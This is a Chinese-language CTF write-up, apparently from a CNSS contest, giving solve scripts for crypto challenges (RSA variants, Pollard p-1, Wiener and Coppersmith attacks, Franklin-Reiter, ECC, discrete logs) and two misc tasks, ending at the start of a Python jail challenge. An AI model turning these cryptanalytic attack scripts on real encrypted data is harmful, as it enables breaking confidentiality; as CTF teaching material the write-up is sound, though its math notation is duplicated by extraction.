a/d是整数，m/d也是整数，所以，d∣ba/d是整数，m/d也是整数，所以，d|ba/d是整数，m/d也是整数，所以，d∣b
(a/d)∗x+(m/d)∗y=b/d，随着y值变化，x存在d个不同余的解，d个解关于m/d同余(a/d)*x+(m/d)*y=b/d，随着y值变化，x存在d个不同余的解，d个解关于m/d同余(a/d)∗x+(m/d)∗y=b/d，随着y值变化，x存在d个不同余的解，d个解关于m/d同余
ax′∗(b/d)+my′∗(b/d)=d∗(b/d)=bax'*(b/d)+my'*(b/d)=d*(b/d)=bax′∗(b/d)+my′∗(b/d)=d∗(b/d)=b
可以看到x′∗(b/d)是方程的解，但它可能是负数，加个数即可可以看到x'*(b/d)是方程的解，但它可能是负数，加个数即可可以看到x′∗(b/d)是方程的解，但它可能是负数，加个数即可
最终，最小整数解为(在这里m=m/d)，(x∗(b/d)+m)%m最终，最小整数解为(在这里m=m/d)，(x*(b/d)+m)\%m最终，最小整数解为(在这里m=m/d)，(x∗(b/d)+m)%m

`cnss{Subgroup @nd Eucl1d algOrithm 1s eleg4nt.}`
考点`同余方程求解`

## 🌔 卜算子

```py
"""
from Crypto.Util.number import *
from secret import flag
p, q, r = getPrime(512), getPrime(512), getPrime(512)
n = p * q * r
e = 65537
m = bytes_to_long(flag)
c = pow(m, e, n)
print('p =', p)
print('q =', q)
print('n =', n)
print('c =', c)
'''
p = 12253096079262730693787845304459770181159272160708761390419517461435886798119494973936186382645490774511179747402693066192362104144553287739427091488849987
q = 9656184899794050073098614505490788837141112476549205418072011388278372195682566976277132351856116300104728124405389485440262266612903835574949734938773879
n = 1068394811940475700113916170772008310607904879176073274337669322446687936907143981238893756179197975634434673229920275765973807209412891205884402965483756254507691419368528133959132303476165747992107800736918701005971552264644185146124560027884795936191839406241406301141310602020436434278421529178345240902508007101551941438277539664839258109542374751444222500079818129540895166090788487787028178055561786822480872065405947357363186718845196587434430898650662917
c = 364812620179131273680130240148084836403846027393384913159162092631491386521136431985815726041640268869899250546875572473450702105133851945618590296616284218872409897353796638895758963083075264218372930102765065661636950920355098372841435042642748593167374414989630427181232399218196685772309403529745406119979371226428026631723070867224675860939203796555567951762311063010081727524747799375832842589314306700599116049075415601108806973017635507910763925927172362
'''
"""
import hashlib
from sympy import *
import gmpy2
from Crypto.Util.number import *
p =
q =
n =
c =
e = 65537
r = n//p//q
d = inverse(e, (p-1)*(q-1)*(r-1))
print(long_to_bytes(pow(c, d, n)))
```

`cnss{1t is similar to two-prime RSA....}`
考点`最基本的RSA`

## 🐠 Fun_factoring

```py
import random
from Crypto.Util.number import *
from gmpy2 import next_prime
from secret import flag1, flag2
def init():
    primes = []
    p = 1
    while len(primes) < 100:
        p = next_prime(p)
        primes.append(int(p))
    return primes
primes = init()
p1 = getPrime(256)
while True:
    q1 = 1
    while q1.bit_length() < 255:
        q1 *= random.choice(primes)
    q1 = q1 + 1
    if isPrime(q1):
        break
n1 = p1 * q1
e = 65537
m1 = bytes_to_long(flag1)
c1 = pow(m1, e, n1)
print(f'{n1 = }')
print(f'{c1 = }')
m2 = bytes_to_long(flag2)
p2 = getPrime(256)
q2 = getPrime(256)
n2 = p2 * q2
c2 = pow(m2, e, n2)
phi = (p2 - 1) * (q2 - 1)
e2 = getPrime(256)
d2 = inverse(e2, phi)
hint1 = getPrime(256) * n2
hint2 = e2 * d2
print(f'{c2 = }')
print(f'{hint1 = }')
print(f'{hint2 = }')
'''
n1 = 29993156790273796411588637755401407649619741972315831791586727944419911570896819043688187483218756247767784823799572993962152654560761989054087817767687901
c1 = 28308885699728621592812918494757273712938007912315485487807230648420711341284570451708049371754826651903406663574768899937862287581243099737368091309807825
c2 = 3677242432073556679040222440039877927024312077564452145956625214187804614184186227277646425370459616386984491952553180136037741092781602470053045143802537
hint1 = 397340046977096077577115578026599912881304442662450049334426974861677656259439266980515145452369301652618056238525786266286451780972189318240092026572582216328286841448920434798083168400087303822060653407466964485682775061825982767
hint2 = 42319976894927564843833810567252442522907372281560684051129782019144211533194692653447095916384084531450449319697685128778953472384491084162072476640254892049041007337641419872550411941455264025858397584349456909103991157799852081
'''
from Crypto.Util.number import *
import random
def Poolard_p_1(N):
    a, n = 2, 2
    while True:
        a = pow(a, n, N)
        res = GCD(a-1, N)
        if res != 1 and res != N:
            q = N // res
            return res, q
        n += 1
def getpq(n, ed):
    while True:
        k = ed - 1
        g = random.randint(0, n)
        while k % 2 == 0:
            k = k//2
            temp = pow(g, k, n)-1
            if GCD(temp, n) > 1 and temp != 0:
                return GCD(temp, n), n//GCD(temp, n)
e = 65537
n1 =
c1 =
c2 =
hint1 =
hint2 =
# p, q =
p, q = Poolard_p_1(n1)
phi = (p-1)*(q-1)
d = inverse(e, phi)
flag1 = long_to_bytes(pow(c1, d, n1))
n2, r = getpq(hint1, hint2)
p, q = getpq(n2, hint2)
print(p*q == n2)
print(p*q == r)
phi = (p-1)*(q-1)
d = inverse(e, phi)
flag2 = long_to_bytes(pow(c2, d, n2))
print(flag1)
print(flag2)
```

`q1-1`是光滑数(可以分解为小素数乘积的正整数)，可以用`Pollard's p-1`算法分解`n1`，这里数比较小，也可以直接分

`hint2 = e2 * d2`，想起了，知道`e*d,n`可以分解`n`

![](./images/08.webp)

那么，同理，是否可以用`hint2`分解`hint1`呢？答案是可以的
为什么呢？原因很简单，我们满足条件
ged−1≡1(mod hint1)g^{ed-1}\equiv 1(mod\ hint1)ged−1≡1(mod hint1)
即可
根据欧拉定理
gϕ(n2)∗(r−1)≡1(mod hint1)g^{\phi (n_{2})*(r-1)}\equiv 1(mod\ hint1)gϕ(n2​)∗(r−1)≡1(mod hint1)
而，ed−1=kϕ(n2)，测试可知，k>>r−1而，ed-1=k\phi(n_{2})，测试可知，k>>r-1而，ed−1=kϕ(n2​)，测试可知，k>>r−1
所以也可以满足

```bash
b'cnss{1f_y0u_Kn0w_Pollard_y0u_Kn0w_1t_4ll}'
b'cnss{Factoring_the_modulus_1s_FUn_fuN_Fun_f0r_The_whOLe_F4miLY!}'
```

考点`Pollard's p-1算法，通过e*d分解n`

## 🦢 BabyCurve

```py
from Crypto.Cipher import AES
from os import urandom
from Crypto.Util.Padding import pad
from Crypto.Util.number import *
from secret import flag
def encrypt(data, key):
    cipher = AES.new(key, AES.MODE_ECB)
    enc = cipher.encrypt(pad(data, AES.block_size))
    return enc
p = 9348030992978262347982920431034912130716881552084115381757548130699185130820479730646974634141092089651314678852571714802122984104452942803209295252010181
a = 7763518046982192251231517150944105482004832971680748456996310159078009542876654956303764776823623497403884988108392624824526960061132573798331838835960909
b = 10997613169313236085705837600762108982163011398922795151006166411501358991822489779966644769325114384948484844491824976044124478063235526767931678399125511
E = EllipticCurve(GF(p), [a, b])
e = 65537
while True:
    key = urandom(16)
    x = ZZ(bytes_to_long(key))
    if E.is_x_coord(x):
        break
enc = encrypt(flag, key)
P = E.lift_x(x)
Q = e * P
print(f'Q = {(Q[0], Q[1])}')
print(f'{enc = }')
"""
Q = (702269728158503157149596097443623465665001736303612719716566418594125500303838352102906729735173073066319779069987350585597471722439620961396365725087358, 7741251535874845030195254089473397439416170375681731646623904995909698213716045714883145323049811857989495704699439881764120694648581710750825272993480662)
enc = b'c\xea\x0eO\xf1V\n"\xf4\xd5V\x10\x06\x85\xd8a\xe5`\xab\xd4\x9b\x96Fz+:\x0b\xaeg-\x92\xe6\xfb:\xc7\xaf\x1b<\x04\xf0\x81\xb8\xbf\xc6\x96\x16q\x17\xd0\xb4F\x92L]\xa4\xe9|\xe1\xafg?\x1c\x88u{\x91\xe5=\x0c\xdb\xb6S\x02\xdd4\x90F.\xe8\xa9'
"""
# sage
from Crypto.Util.number import *
p =
a =
b =
E = EllipticCurve(GF(p), [a, b])
e = 65537
Q =
Q=E.point(Q)
d=inverse(e,E.order())
P=d*Q
x=P[0]
def decrypt(data, key):
    cipher = AES.new(key, AES.MODE_ECB)
    dec = cipher.decrypt(data)
    return dec
enc = b'c\xea\x0eO\xf1V\n"\xf4\xd5V\x10\x06\x85\xd8a\xe5`\xab\xd4\x9b\x96Fz+:\x0b\xaeg-\x92\xe6\xfb:\xc7\xaf\x1b<\x04\xf0\x81\xb8\xbf\xc6\x96\x16q\x17\xd0\xb4F\x92L]\xa4\xe9|\xe1\xafg?\x1c\x88u{\x91\xe5=\x0c\xdb\xb6S\x02\xdd4\x90F.\xe8\xa9'
print(decrypt(enc, long_to_bytes(int(x))))
```

`Q = e * P`，给定公私钥计算基点，`P = Q*inverse(e,E.order())`
`cnss{The elliptic curve 0ver a fin1te f1eld is an ab3lian group!}`

考点`ECC的简单解密，已知公私钥求基点+AES`

## 🔑 Small private key

```py
from Crypto.Util.number import *
from secret import flag
p = getPrime(512)
q = getPrime(512)
n = p**2 * q
beta = 0.17
d = getPrime(int(n.bit_length() * beta))
phi = p * (p - 1) * (q - 1)
e = inverse(d, phi)
m = bytes_to_long(flag)
c = pow(m, e, n)
print(f"{e = }")
print(f"{n = }")
print(f"{c = }")
"""
e = 99229505005010231229812309405118621210000665411317929329600320339351298536042106221904006618372016899838834315350282056201576780947332634472383794182914396787560149770087768346108970874622698958641239168672884943722683097496196568051260666405536471900271607250500649553508481028777575476228205350216263899864839231023168979708315202587104442940310612179957452668838181940302165426024768292895768359058100485442771122055233699699591861456009579197208612724634653
n = 777932066471261253953635643543769273870576807001853821365002899038017652136640326606707541086305255419688451331308105858262381681205657118149670724969402173491693110671887550886032285747295962582655746980079520315019448934437742771629769039207570002600238133829941166519652324878087610266956030449933384381670213413005273221487049001640280300893616812980727738757188984406451974046745624206457936867759992076616467784551949417643382015447862723484003189099322113
c = 315162533057119030644069576898014821746187831990641977888442441986396488578480924344830827691640071104116111429579458497274291449212879753454215527936892759921631840278976085540574066181311866181244489267112630519512826615435097016920565522260797348024774745088674028891909401404506165402416608686728774514537539009768594970540227164117320018763121106885108998344223691343126585144804733329828035450075042672319188914135360404008915353519214959250876459809490891
"""
from Crypto.Util.number import *
import gmpy2
e =
n =
c =
class ContinuedFraction():
    def __init__(self, numerator, denumerator):
        self.numberlist = []
        self.fractionlist = []
        self.GenerateNumberList(numerator, denumerator)
        self.GenerateFractionList()
    def GenerateNumberList(self, numerator, denumerator):
        while numerator != 1:
            quotient = numerator//denumerator
            remainder = numerator % denumerator
            self.numberlist.append(quotient)
            numerator = denumerator
            denumerator = remainder
    def GenerateFractionList(self):
        self.fractionlist.append([self.numberlist[0], 1])
        for i in range(1, len(self.numberlist)):
            numerator = self.numberlist[i]
            denumerator = 1
            for j in range(i):
                temp = numerator
                numerator = denumerator+numerator*self.numberlist[i-j-1]
                denumerator = temp
            self.fractionlist.append([numerator, denumerator])
n_3 = gmpy2.iroot(n, 3)[0]
near = n-(2*pow(n_3, 2)-n_3)
a = ContinuedFraction(e, near)
result = []
for k, d in a.fractionlist:
    if k == 0:
        continue
    if (e * d - 1) % k != 0:
        continue
    phi = (e * d - 1) // k
    result.append(phi)
for phi in result:
    d = inverse(e, phi)
    flag = long_to_bytes(pow(c, d, n))
    if b'cnss' in flag:
        print(flag)
        break
```

`d`很小，`winner attack`，根据`n=p**2*q`，找到一篇参考
<https://iopscience.iop.org/article/10.1088/1742-6596/622/1/012019/pdf>
ϕ(n)≈n−(2∗n2/3−n1/3)\phi(n)\approx n-(2*n^{2/3}-n^{1/3})ϕ(n)≈n−(2∗n2/3−n1/3)
`cnss{Th1s is the p0wer of continu3d fr@ction hhhhhhh}`

考点`winner attack`

## 🐿️ 物不知数

```py
from Crypto.Util.number import *
from math import prod
from Secret import flag
m = bytes_to_long(flag)
assert m.bit_length() < 256
factors = []
for i in range(4):
    factors.append(getPrime(64))
factors.append(getPrime(256))
n = prod(factors)
g = 7
h = pow(g, m, n)
print('n =', n)
print('h =', h)
'''
n = 3322653117860796307881702118715938603299933196422318170688239817538863269879196751517883984368101175912757699818959313188577820238991745748791220070657861
h = 2124833808496595853801133466156124859021541288125712571058299295082272671181015365259674266573518307514981326822864098542354452199064749348011358863682094
'''
from Crypto.Util.number import *

n =
h =
g = 7
factors = [12147669238962073417, 14971597303591082789,
           15677874518002551319, 16244778999786121217]
m_list = []
n_list = []
for i in factors:
    R = GF(i)
    # m_list.append(discrete_log(R(h),R(g)))
    m_list.append(R(h).log(R(g)))
    n_list.append(i-1)
print(long_to_bytes(crt(m_list, n_list)))
```

<https://www.ruanx.net/pohlig-hellman/>
<https://blog.miskcoo.com/2015/05/discrete-logarithm-problem>
h≡7m(mod n)，离散对数问题(DLP)h\equiv 7^{m}(mod\ n)，离散对数问题(DLP)h≡7m(mod n)，离散对数问题(DLP)
SageMath里面实现的离散对数就是基于大步小步算法(BSGS)和Pohlig−HellmanSageMath里面实现的离散对数就是基于大步小步算法(BSGS)和Pohlig-HellmanSageMath里面实现的离散对数就是基于大步小步算法(BSGS)和Pohlig−Hellman
有两种方法，但貌似第一个(注释掉的那个)太慢了有两种方法，但貌似第一个(注释掉的那个)太慢了有两种方法，但貌似第一个(注释掉的那个)太慢了
h=gm(mod p)，两边取指标，Indgh=m mod ϕ(p)h=g^{m}(mod\ p)，两边取指标，Ind_{g}h=m\ mod\ \phi(p)h=gm(mod p)，两边取指标，Indg​h=m mod ϕ(p)
所以，实际上我们BAGS得到的m，是在模ϕ(p)下的所以，实际上我们BAGS得到的m，是在模\phi(p)下的所以，实际上我们BAGS得到的m，是在模ϕ(p)下的
M=mi mod ϕ(pi)M=m_{i}\ mod\ \phi (p_{i})M=mi​ mod ϕ(pi​)
n的最后一个因子比较大，为减少运行时间，CRT依靠前四个因子也能求解n的最后一个因子比较大，为减少运行时间，CRT依靠前四个因子也能求解n的最后一个因子比较大，为减少运行时间，CRT依靠前四个因子也能求解

`cnss{Wow!The CRT 1s S0 u5eful!}`
考点`DLP+CRT`

## ⚒️ 铜匠的艺术Ⅱ

```py
from Crypto.Util.number import *
from secret import flag
s = bytes_to_long(flag)
p = getPrime(1024)
r1, r2 = getPrime(512), getPrime(512)
b1, b2 = getPrime(246), getPrime(246)
d1 = inverse(s+r1, p) - b1
d2 = inverse(s+r2, p) - b2
print(f'{p = }')
print(f'{d1 = }')
print(f'{d2 = }')
print(f'{r1 = }')
print(f'{r2 = }')
'''
p = 151530040749164553403967983518843577352864270263889106337011110378601036680690471836027157653547709937519393960972849334865341611877035904693178333416457975524708748243011699123245181968472855540946305680746439921799620880630731896672163604054069337581059081562076860588954007665828525502756791219539357191539
d1 = 50083234780783999664902204148367665654965860210705806460611800714011984032825099659257301169981655933116226437075588050862473758014777833755744093767631735454786283542732504816602375269658543953884652005423131768292669188376398437788186070246006877324243974392923640712035990908502571083697320506587058057087
d2 = 91453105340363659854895114107811465809020665893141480802534401849670186432558336798544994184391985650330332142766844489480723736690400200157100330182955996913526651749892519448150014139485635391932575239621990448927615793198397632259445575664911965643266433167901384050043834029621593534439503767913891826664
r1 = 7100211561130020745317757673987451075767374867154791943756942873384127138552062792930795789238580479594394979173335338862606838173069964831049512647184151
r2 = 9000155708454100491902006607890753523170880329077738766151247940110441586305244492413508062919425173224196956216820961804625696491943075045460554703545531
'''
```

**时隔一年再一次出手**

这里除了`flag`未知，还有**两个参数**也未知，那么是否可以打**二元copper**呢？
所以这道题的关键是，通过题目给的两个式子**消去s**

令A=d1+b1,B=d2+b2令A=d_{1}+b_{1},B=d_{2}+b_{2}令A=d1​+b1​,B=d2​+b2​
(s+r1)A≡1 mod p(s+r_{1})A\equiv 1\ mod\ p(s+r1​)A≡1 mod p
(s+r2)B≡1 mod p(s+r_{2})B\equiv 1\ mod\ p(s+r2​)B≡1 mod p
A−1≡(s+r1) mod pA^{-1}\equiv (s+r_{1})\ mod\ pA−1≡(s+r1​) mod p
B−1≡(s+r2) mod pB^{-1}\equiv (s+r_{2})\ mod\ pB−1≡(s+r2​) mod p
A−1−B−1≡(r1−r2) mod pA^{-1}-B^{-1}\equiv (r_{1}-r_{2})\ mod\ pA−1−B−1≡(r1​−r2​) mod p
其实，逆元你也可以理解为倒数吧其实，逆元你也可以理解为倒数吧其实，逆元你也可以理解为倒数吧
A−1−B−1=B−AABA^{-1}-B^{-1}=\frac{B-A}{AB}A−1−B−1=ABB−A​
f(x,y)=AB(r1−r2)−B+A≡0 mod pf(x,y)=AB(r_{1}-r{2})-B+A\equiv 0\ mod\ pf(x,y)=AB(r1​−r2)−B+A≡0 mod p
x=b1,y=b2x=b_{1},y=b_{2}x=b1​,y=b2​
s≡A−1−r1 mod ps\equiv A^{-1}-r_{1}\ mod\ ps≡A−1−r1​ mod p

下面简单套个模板就出了

```py
# sage
from sage.all import *
from Crypto.Util.number import *
import itertools

def small_roots(f, bounds, m=1, d=None):
    if not d:
        d = f.degree()

    R = f.base_ring()
    N = R.cardinality()

    f /= f.coefficients().pop(0)
    f = f.change_ring(ZZ)

    G = Sequence([], f.parent())
    for i in range(m + 1):
        base = N ^ (m - i) * f ^ i
        for shifts in itertools.product(range(d), repeat=f.nvariables()):
            g = base * prod(map(power, f.variables(), shifts))
            G.append(g)

    B, monomials = G.coefficient_matrix()
    monomials = vector(monomials)

    factors = [monomial(*bounds) for monomial in monomials]
    for i, factor in enumerate(factors):
        B.rescale_col(i, factor)

    B = B.dense_matrix().LLL()

    B = B.change_ring(QQ)
    for i, factor in enumerate(factors):
        B.rescale_col(i, 1 / factor)

    H = Sequence([], f.parent().change_ring(QQ))
    for h in filter(None, B * monomials):
        H.append(h)
        I = H.ideal()
        if I.dimension() == -1:
            H.pop()
        elif I.dimension() == 0:
            roots = []
            for root in I.variety(ring=ZZ):
                root = tuple(R(root[var]) for var in f.variables())
                roots.append(root)
            return roots

    return []

p = 151530040749164553403967983518843577352864270263889106337011110378601036680690471836027157653547709937519393960972849334865341611877035904693178333416457975524708748243011699123245181968472855540946305680746439921799620880630731896672163604054069337581059081562076860588954007665828525502756791219539357191539
d1 = 50083234780783999664902204148367665654965860210705806460611800714011984032825099659257301169981655933116226437075588050862473758014777833755744093767631735454786283542732504816602375269658543953884652005423131768292669188376398437788186070246006877324243974392923640712035990908502571083697320506587058057087
d2 = 91453105340363659854895114107811465809020665893141480802534401849670186432558336798544994184391985650330332142766844489480723736690400200157100330182955996913526651749892519448150014139485635391932575239621990448927615793198397632259445575664911965643266433167901384050043834029621593534439503767913891826664
r1 = 7100211561130020745317757673987451075767374867154791943756942873384127138552062792930795789238580479594394979173335338862606838173069964831049512647184151
r2 = 9000155708454100491902006607890753523170880329077738766151247940110441586305244492413508062919425173224196956216820961804625696491943075045460554703545531

PR.<x,y> = PolynomialRing(Zmod(p))
f = (r1-r2)*(d1+x)*(d2+y)-(d2-d1)-(y-x)
res = small_roots(f, (2^246,2^246),m=1,d=3)
for root in res:
    b1,b2 = root
    s=(inverse(d1+b1,p)-r1)%p
    print(long_to_bytes(int(s)).decode())
    break
```

## ⛏️ 铜匠的艺术Ⅰ

```py
from Crypto.Util.number import *
from secret import flag
m = bytes_to_long(flag)
assert m.bit_length() < 512
N = 1024
P = 256
p = getPrime(P)
q = getPrime(N-P)
n = p * q
d = p
e = inverse(d, (p-1)*(q-1))
c = pow(m, e, n)
print(f'{n = }')
print(f'{c = }')
'''
n = 118542873900747265901972229877883243863455720266210015956664954705111625457638899855027122945522479781037404808597170399339837193705757680088860677997958907356598337673929983523887709805385841477614948436454673040596579313465066950050748901502261100925866106567136278276272183814389727065752049737673528788851
c = 85091710660465995062917932706421029612933738881922031822674968124253137988309351810508978584348197911485561426918031817399685522559286375310408913518074664331882588344176796591922444160725511070449908851983275493777666568865120499654769828318792734657142197271358769027319683651960777955741591424859221331570
'''
```

铜匠攻击`coppersmith`
[https://jayxv.github.io/2020/08/13/密码学学习笔记之coppersmith/](https://jayxv.github.io/2020/08/13/%E5%AF%86%E7%A0%81%E5%AD%A6%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0%E4%B9%8Bcoppersmith/)
应用到了`boneh durfee attack`，问题是`e`未知
<https://github.com/mimoo/RSA-and-LLL-attacks/blob/master/boneh_durfee.sage>

`Lazzaro`佬的总结<https://www.cnblogs.com/404p3rs0n/p/15542587.html>
问了一下出题人，讲了一下想法，没有理我……

时隔半年，混成密码老手再来看这题，也是直接提取到关键信息了，`unbalanced rsa`，而且`d=p`是可以利用的，先看看[弱化版本](https://blog.maple3142.net/2021/12/07/hitcon-ctf-2021-writeups/#a-little-easy-rsa)
如果题目给出`e`的话，e∗n≡e∗p∗q≡q≡e∗d∗q≡q mod ϕ(n)e*n\equiv e*p*q\equiv q\equiv e*d*q\equiv q\ mod\ \phi(n)e∗n≡e∗p∗q≡q≡e∗d∗q≡q mod ϕ(n)
2e∗n≡2q mod n2^{e*n}\equiv 2^{q}\ mod\ n2e∗n≡2q mod n
2e∗n≡2q≡2 mod q2^{e*n}\equiv 2^{q}\equiv 2\ mod\ q2e∗n≡2q≡2 mod q
q=GCD(2e∗n−2,n)q=GCD(2^{e*n}-2,n)q=GCD(2e∗n−2,n)

强化版，不给`e`
c′≡me∗n≡m mod qc'\equiv m^{e*n}\equiv m\ mod\ qc′≡me∗n≡m mod q

![](./images/09.webp)

```py
# sage
from Crypto.Util.number import *
n = 118542873900747265901972229877883243863455720266210015956664954705111625457638899855027122945522479781037404808597170399339837193705757680088860677997958907356598337673929983523887709805385841477614948436454673040596579313465066950050748901502261100925866106567136278276272183814389727065752049737673528788851
c = 85091710660465995062917932706421029612933738881922031822674968124253137988309351810508978584348197911485561426918031817399685522559286375310408913518074664331882588344176796591922444160725511070449908851983275493777666568865120499654769828318792734657142197271358769027319683651960777955741591424859221331570
PR.<x> = PolynomialRing(Zmod(n))
f = pow(c, n, n) - x
f = f.monic()
res = f.small_roots(beta=0.67, epsilon=0.04)
print(long_to_bytes(int(res[0])).decode())
```

## 😋 叒是欧几里得

```py
from Crypto.Util.number import *
from random import randint
from secret import flag
m = bytes_to_long(flag)
assert m.bit_length() < 240
p, q = getPrime(512), getPrime(512)
n = p * q
e = 127
delta = getPrime(1024)
c1 = pow(m + delta * randint(1, 16), e, n)
c2 = pow(m + delta * randint(1, 16), e, n)
print('n =', n)
print('delta =', delta)
print('c1 =', c1)
print('c2 =', c2)
'''
n = 79724747744041714288953392952463874801997705081106902943284648733918149185753839937134265686183985428507199115581472568110843698105733584732275660165830029909359483267387801214496783177450040180595781619052234234214466384716761078975184418283511523324752507723140024391761761919034003871792556646981516016829
delta = 126231068620420223973893815509531523980528675989214589653267161043503977208634759494599578611297423840582424158720324586085466134446749572141985881213834874797105681653543775703457635235713661837619943424874322621237629070789752447854720667927421977431676296802472297153819769740875671325555175485801487562317
c1 = 36578233020971843140854855402047493686821205871189638550273647983442002301763881467104013416020830811359646176983834496945892080167342879776467612198963515145695205542184908041221340742020262320462349152920227384763155486786470112042989101020262194775511567104383189663255042081708258269604855798589456059252
c2 = 217496152646372905195410265855757862997908815896427895285321483108430164363119052551898699474219390009044650355199849989937145012074237320274174148963137082335030402537136022883092093136277846069764849794019465924895060791502105277845493988301747611257009487302383938540250170857241135318332565447081257370
'''
from Crypto.Util.number import *
def franklinReiter(n, e, b, c1, c2):
    R.<X> = Zmod(n)[]
    f1 = X ^ e - c1
    f2 = (X + b) ^ e - c2
    # 返回的是首一多项式，coefficients()返回多项式各项式的系数，项式次数递增，所以第0项是常数
    m_ = GCD(f1, f2).coefficients()[0]
    return Integer(n - m_)  # 由于tmp其实是 -m % n,所以这里给他转换回去。
def GCD(a, b):
    if (b == 0):
        return a.monic()# 返回首一多项式，即多项式最高次的项式系数为1
    else:
        return GCD(b, a % b)
e = 127
n =
c1 =
c2 =
delta =
for i in range(16):
    M = franklinReiter(n, e, i*delta, c1, c2)
    for j in range(16):
        flag=long_to_bytes((M-j*delta+n)%n)
        # 防止 M-j*delta 是负数
        if b'cnss' in flag:
            print(flag)
            break
```

翻阅学习`coppersmith`时学到的，[https://jayxv.github.io/2020/08/13/密码学学习笔记之coppersmith/](https://jayxv.github.io/2020/08/13/%E5%AF%86%E7%A0%81%E5%AD%A6%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0%E4%B9%8Bcoppersmith/)，`Van1sh`Orzz，实例第五关

c1=(m+r1)emod nc1=(m+r_{1})^{e}mod\ nc1=(m+r1​)emod n
c2=(m+r2)emod nc2=(m+r_{2})^{e}mod\ nc2=(m+r2​)emod n
M1=m+r1M_{1}=m+r_{1}M1​=m+r1​
M2=m+r2=M1+r=f(M1)M_{2}=m+r_{2}=M_{1}+r=f(M_{1})M2​=m+r2​=M1​+r=f(M1​)

Xe−c1≡0(mod n)X^{e}-c1\equiv 0(mod\ n)Xe−c1≡0(mod n)
f(X)e−c2≡0(mod n)f(X)^{e}-c2\equiv 0(mod\ n)f(X)e−c2≡0(mod n)
对于这两个多项式，有一个公共解：M1对于这两个多项式，有一个公共解：M_{1}对于这两个多项式，有一个公共解：M1​

多项式除法的基本定理，即因子定理多项式除法的基本定理，即因子定理多项式除法的基本定理，即因子定理
如果P(X)是一个多项式，且M1是一个数使得P(M1)=0，那么X−M1是P(X)的一个因子如果P(X)是一个多项式，且M_{1}是一个数使得P(M_{1})=0，那么X−M_{1}是P(X)的一个因子如果P(X)是一个多项式，且M1​是一个数使得P(M1​)=0，那么X−M1​是P(X)的一个因子
即，存在另一个多项式Q(X)，使得P(X)=(X−M1)Q(X)即，存在另一个多项式Q(X)，使得P(X)=(X-M_{1})Q(X)即，存在另一个多项式Q(X)，使得P(X)=(X−M1​)Q(X)

那么有，(X−M1)Q(X1)≡0(mod n)那么有，(X-M_{1})Q(X_{1})\equiv 0(mod\ n)那么有，(X−M1​)Q(X1​)≡0(mod n)
(X−M1)Q(X2)≡0(mod n)(X-M_{1})Q(X_{2})\equiv 0(mod\ n)(X−M1​)Q(X2​)≡0(mod n)
根据单调性可知，方程有唯一解M1，则Q(Xi)不可再因式分解，彼此互素根据单调性可知，方程有唯一解M_{1}，则Q(X_{i})不可再因式分解，彼此互素根据单调性可知，方程有唯一解M1​，则Q(Xi​)不可再因式分解，彼此互素
对俩多项式GCD，得到X−M1，但模n的情况下，得到X+M′的形式对俩多项式GCD，得到X-M_{1}，但模n的情况下，得到X+M'的形式对俩多项式GCD，得到X−M1​，但模n的情况下，得到X+M′的形式
M′=−M1(mod n)，最终，M=−M′(mod n)M'=-M_{1}(mod\ n)，最终，M=-M'(mod\ n)M′=−M1​(mod n)，最终，M=−M′(mod n)
第一次爆破，是对M1M2的差值进行爆破第一次爆破，是对M_{1}M_{2}的差值进行爆破第一次爆破，是对M1​M2​的差值进行爆破
最后，对M1进行随机数爆破，得到最后，对M_{1}进行随机数爆破，得到最后，对M1​进行随机数爆破，得到

`cnss{Half-GCD 1s so u5eful!}`
考点`Related Message Attack`

## ⚽ Permutation

```py
from sage.all import *
import hashlib
from secret import flag
P = Permutations(256).random_element()
print(P**2)
print([x^y for x,y in zip(hashlib.sha512(str(P).encode()).digest(), flag)])
'''
[37, 12, 147, 180, 109, 42, 193, 61, 114, 167, 89, 229, 47, 30, 139, 226, 238, 200, 152, 210, 201, 103, 236, 130, 53, 16, 132, 39, 64, 29, 99, 36, 8, 4, 124, 58, 145, 54, 211, 223, 242, 146, 234, 43, 143, 235, 173, 231, 62, 115, 121, 9, 131, 102, 255, 49, 217, 24, 17, 212, 21, 117, 163, 172, 28, 68, 233, 25, 166, 67, 137, 136, 122, 207, 196, 222, 106, 128, 108, 156, 74, 220, 33, 83, 120, 45, 76, 170, 104, 133, 78, 254, 57, 191, 183, 181, 253, 123, 112, 134, 96, 44, 240, 195, 6, 82, 216, 7, 192, 111, 189, 190, 71, 98, 70, 218, 127, 251, 155, 256, 159, 19, 151, 252, 113, 116, 59, 160, 239, 92, 148, 202, 169, 248, 129, 203, 187, 27, 23, 153, 13, 162, 144, 51, 38, 10, 41, 107, 81, 186, 177, 164, 204, 20, 161, 157, 52, 224, 119, 14, 228, 72, 250, 69, 140, 101, 214, 205, 174, 77, 118, 232, 86, 176, 219, 91, 215, 60, 158, 197, 194, 221, 2, 94, 87, 88, 245, 80, 154, 5, 165, 40, 79, 150, 26, 126, 15, 3, 105, 175, 48, 50, 55, 206, 237, 90, 149, 184, 243, 31, 65, 11, 182, 84, 18, 199, 141, 85, 225, 142, 66, 185, 178, 179, 125, 93, 247, 75, 208, 171, 97, 246, 227, 46, 1, 34, 209, 110, 56, 22, 32, 135, 168, 244, 230, 95, 138, 73, 249, 100, 35, 63, 213, 241, 198, 188]
[218, 197, 209, 36, 168, 67, 208, 21, 66, 22, 197, 141, 81, 24, 174, 245, 184, 56, 60, 64, 228, 224, 33, 91, 234, 61, 68, 241, 222, 169, 216, 172, 219, 43, 39, 37, 249, 11]
'''
```

这题其实是原题，**bricsctf-2023-Quals**，可参考小鸡块师傅的[博客-sqrt](https://tangcuxiaojikuai.xyz/post/97bbcbc9.html)

[解题脚本](https://github.com/C4T-BuT-S4D/bricsctf-2023-stage1/blob/master/tasks/crp/sqrt/solve/5.py)，貌似跑不起来……，就此作罢了

# Misc

## 🙈 尔辈不能究物理

`doc和docx的区别中较大的区别就是文件格式不同，一个是二进制一个为XML格式`

用解压工具打开，`word/media`

![](./images/10.webp)

`W5_w0RD_Bt_M3!}`

`word/embeddings/oleObject21.bIn`
`010`或者记事本打开，发现
`cnss{N0bodY_Kn0`
发现两段`flag`的生成时间都是比赛开始的前一天晚上

`flag: cnss{N0bodY_Kn0W5_w0RD_Bt_M3!}`

## ✨ 星光下的梦想

`Audacity`查看频谱图

![](./images/11.webp)

有点模糊，但也试出来了
`CNSS{DR34M~UND3RN347H~5T4R11GH7}`

## ⛓️ jailbreak

```py
jail-0.py
# FROM python:3.12.3-alpine
import base64
import ast
BANNER = """
          .?77777777777777$.
          777..777777777777$+
         .77    7777777777$$$
         .777 .7777777777$$$$
         .7777777777777$$$$$$
